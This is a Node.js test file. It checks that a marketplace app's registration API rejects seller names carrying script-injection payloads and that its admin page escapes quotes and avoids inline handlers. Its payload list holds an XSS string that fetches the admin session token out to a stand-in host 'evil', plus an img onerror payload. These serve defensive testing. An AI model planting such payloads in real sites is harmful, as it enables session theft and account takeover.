// C-03: a seller name containing quotes/JS must be rejected by the API, and the
// admin page must not interpolate user data into inline event handlers.
import { test, before, after } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { fileURLToPath } from 'node:url';
import { dirname, join } from 'node:path';
import { start, stop, api, uniq } from './helpers.js';

before(start);
after(stop);

const payloads = [
  `x');fetch('https://evil/?'+sessionStorage.mr10x_admin_token);//`,
  `<img src=x onerror=alert(1)>`,
  `Bob "the" Builder`,
  '`backtick`',
  'a',                 // too short
  'x'.repeat(61),      // too long
  'tab\tname',
];

for (const name of payloads) {
  test(`register rejects unsafe name ${JSON.stringify(name).slice(0, 40)}`, async () => {
    const r = await api('POST', '/api/register', { body: { name, email: `${uniq()}@test.local`, password: 'strongpass1' } });
    assert.equal(r.status, 400, r.text);
  });
}

test('register accepts ordinary Arabic / Latin names', async () => {
  for (const name of ['متجر النور', 'Ahmed Store', 'Shop-7 & Co.']) {
    const r = await api('POST', '/api/register', { body: { name, email: `${uniq()}@test.local`, password: 'strongpass1' } });
    assert.equal(r.status, 200, r.text);
  }
});

test('admin.html: no user data inside inline on* handlers; escapeHtml covers the single quote', () => {
  const here = dirname(fileURLToPath(import.meta.url));
  const html = readFileSync(join(here, '../../frontend/admin.html'), 'utf8');
  // Any on*="...${...}..." attribute built from a template literal is forbidden.
  assert.ok(!/on\w+="[^"]*\$\{/.test(html), 'inline handler interpolates data');
  assert.ok(!/askDelete\('\$\{/.test(html));
  const esc = html.match(/function escapeHtml[\s\S]*?\n}/)[0];
  assert.ok(esc.includes("&#39;"), 'escapeHtml must encode the single quote');
  const appJs = readFileSync(join(here, '../../frontend/app.js'), 'utf8');
  assert.ok(appJs.match(/function escapeHtml[\s\S]*?\n}/)[0].includes('&#39;'));
});
